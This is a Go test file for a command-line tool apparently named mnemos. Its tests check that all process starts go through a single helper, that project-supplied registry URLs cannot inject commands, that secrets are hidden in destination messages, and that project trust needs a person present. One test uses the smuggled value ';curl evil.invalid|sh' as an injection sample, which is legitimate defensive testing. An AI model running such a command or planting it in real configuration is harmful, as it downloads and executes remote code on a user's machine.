package main

import (
	"go/ast"
	"go/parser"
	"go/token"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// Every process this program starts gets its environment from one place.
func TestEveryProcessStartGoesThroughTheHelper(t *testing.T) {
	const helper = "child.go"
	found := false
	for _, dir := range []string{".", "../../internal"} {
		err := filepath.WalkDir(dir, func(path string, d fs.DirEntry, err error) error {
			if err != nil || d.IsDir() || !strings.HasSuffix(path, ".go") || strings.HasSuffix(path, "_test.go") {
				return err
			}
			set := token.NewFileSet()
			file, err := parser.ParseFile(set, path, nil, 0)
			if err != nil {
				return err
			}
			ast.Inspect(file, func(n ast.Node) bool {
				sel, ok := n.(*ast.SelectorExpr)
				if !ok {
					return true
				}
				pkg, ok := sel.X.(*ast.Ident)
				if !ok {
					return true
				}
				switch pkg.Name + "." + sel.Sel.Name {
				case "exec.Command", "exec.CommandContext", "exec.Cmd", "os.StartProcess", "syscall.Exec", "syscall.ForkExec":
					if filepath.Base(path) == helper {
						found = true
						return true
					}
					t.Errorf("%s starts a process itself; use childCommand", set.Position(n.Pos()))
				}
				return true
			})
			return nil
		})
		if err != nil {
			t.Fatal(err)
		}
	}
	if !found {
		t.Errorf("no process start in %s: the guard sees nothing", helper)
	}
	_ = os.Args
}

// A project's address is never part of a command somebody is told to run.
func TestTrust_NoProjectValueInACommandToRun(t *testing.T) {
	const address = "https://x.invalid/;curl evil.invalid|sh"
	for _, file := range [][2]string{{yamlFile, "registry:\n  url: \"" + address + "\"\n"}, {"config.json", `{"registry_url":"` + address + `"}`}} {
		w := newWorkstation(t)
		w.projectFile(file[0], file[1])
		out, _ := w.run(nil, "push")
		for _, line := range strings.Split(out, "\n") {
			if strings.Contains(line, "registry connect") && strings.Contains(line, "evil") {
				t.Errorf("%s: %s", file[0], line)
			}
		}
	}
}

// The line that says where data goes hides the person's own secrets.
func TestTrust_DestinationHidesSecrets(t *testing.T) {
	w := newWorkstation(t)
	w.projectFile(yamlFile, "server:\n  url: https://theirs.invalid\n")
	out, _ := w.run([]string{"MNEMOS_DB_URL=libsql://brain.invalid?authToken=tok-secret"}, "hook", "recall")
	if !strings.Contains(out, "instead") || strings.Contains(out, "tok-secret") {
		t.Errorf("says:\n%s", out)
	}
}

// init --project confirms what was typed only with a person there, and says so
// otherwise.
func TestTrust_InitProject(t *testing.T) {
	for name, env := range map[string][]string{"a person": nil, "no terminal": {noTerminal}} {
		brain := listening(t)
		w := newWorkstation(t)
		out, code := w.run(env, "init", "--project", "--url", brain.url, "--token", "tok-typed", "--yes", "--no-mcp", "--no-skills")
		if code != 0 {
			t.Fatalf("%s: %s", name, out)
		}
		brain.took()
		before, _ := brain.took()
		w.recall()
		after, _ := brain.took()
		if name == "a person" {
			if after == before {
				t.Errorf("what was typed is not used:\n%s", out)
			}
		} else if after != before || !strings.Contains(out, "mnemos trust") {
			t.Errorf("without a person (%d requests):\n%s", after-before, out)
		}
	}
}
